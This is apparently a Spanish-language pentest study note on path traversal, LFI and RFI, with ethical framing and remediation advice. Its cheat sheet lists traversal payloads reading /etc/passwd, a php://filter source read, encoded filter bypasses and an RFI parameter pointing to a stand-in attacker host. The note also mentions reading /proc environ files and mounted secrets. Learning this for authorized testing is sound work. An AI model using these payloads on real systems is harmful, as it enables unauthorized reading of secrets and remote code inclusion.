---
titulo: "Path traversal LFI y RFI"
categoria:
  - "13. Penetration Tester — Web y API"
tags:
  - "mapa-tecnologico"
  - "nivel-dominar"
  - "pentest"
  - "03-web-y-api"
  - "guia-completa"
nivel: dominar
estrella: false
tipo: guia
estado: completa
actualizado: 2026-11-29
relacionado_con:
  - "[[Deserialización y subida de archivos]]"
  - "[[Gestión de secretos]]"
  - "[[Kubernetes RBAC y escape]]"
  - "[[APIs REST y GraphQL]]"
  - "[[Principio de menor privilegio]]"
  - "[[INDICE - Web y API]]"
  - "[[PENETRATION-TESTER]]"
---

# Path traversal LFI y RFI — Guía completa 🧰

> Leer archivos del servidor aprovechando rutas mal validadas. Guía base de la rama **Penetration Tester** del Mapa Tecnológico v2.6.

## 1. Mentalidad: qué es (y qué NO es)

Un `../` es una pregunta sobre confianza en rutas. LFI lee archivos locales; RFI intenta incluir uno remoto. El objetivo es medir qué se filtra, no vaciar el disco.

## 2. Instalación y primeros pasos

- `burp`, `curl`, wordlist de archivos sensibles (`/etc/passwd`, `.env`, `web.config`)
- `xxd` para ver binarios
- contenedor de prueba.

## 3. Cheat sheet

| Comando / idea | Para qué |
|---|---|
| `../../../etc/passwd` | traversal |
| `....//....//etc/passwd` | evasión de filtro |
| `php://filter/convert.base64-encode/resource=index.php` | LFI PHP |
| `?file=http://atacante/x.txt` | RFI |
| `%2e%2e%2f` | codificado |

## 4. Flujo de trabajo / ejemplo mínimo

1. Encontrá parámetro que acepte ruta
2. Probá traversal con distintas profundidades
3. Verificá si hay whitelist de extensión
4. Leé un archivo inocuo de prueba
5. Documentá qué se puede alcanzar
6. Proponé `Path.resolve()` y allowlist.

## 5. Profundidad: qué pasa por dentro

En LFI, la escalada a RCE depende del stack: log poisoning, `php://filter`, `/proc/self/environ`. En RFI, `allow_url_include` suele estar desactivado, pero vale la pena verificarlo. Nunca leas secretos reales como evidencia: basta con probar que el archivo existe.

## 6. Configuración avanzada y rendimiento

En contenedores, revisá también `/proc/1/environ` y los secrets montados: suele revelar configuración sin salir del pod.

## 7. Errores comunes: síntoma → causa → solución

| Síntoma | Causa | Solución |
|---|---|---|
| "El archivo no aparece" | ruta relativa distinta | probá desde `/app` y desde `/` |
| "El filtro bloquea" | normalización | probá codificación URL y doble codificación. |

## 8. Seguridad y buenas prácticas

Si encontrás credenciales, no las usés: reportá el hallazgo y rotúlalo como exposición de secretos.

---

## 9. Ejercicios para dominarlo

1. Leé `/etc/hostname` en tu lab con traversal
2. Explicá por qué `Path.resolve()` ayuda
3. Documentá un bypass de filtro.

---

## 10. Relaciones

[[Deserialización y subida de archivos]] · [[Gestión de secretos]] · [[Kubernetes RBAC y escape]] · [[APIs REST y GraphQL]] · [[Principio de menor privilegio]] · [[INDICE - Web y API]] · [[PENETRATION-TESTER]]

Volver al [[PENETRATION-TESTER]] · índice del módulo [[INDICE - Web y API]]
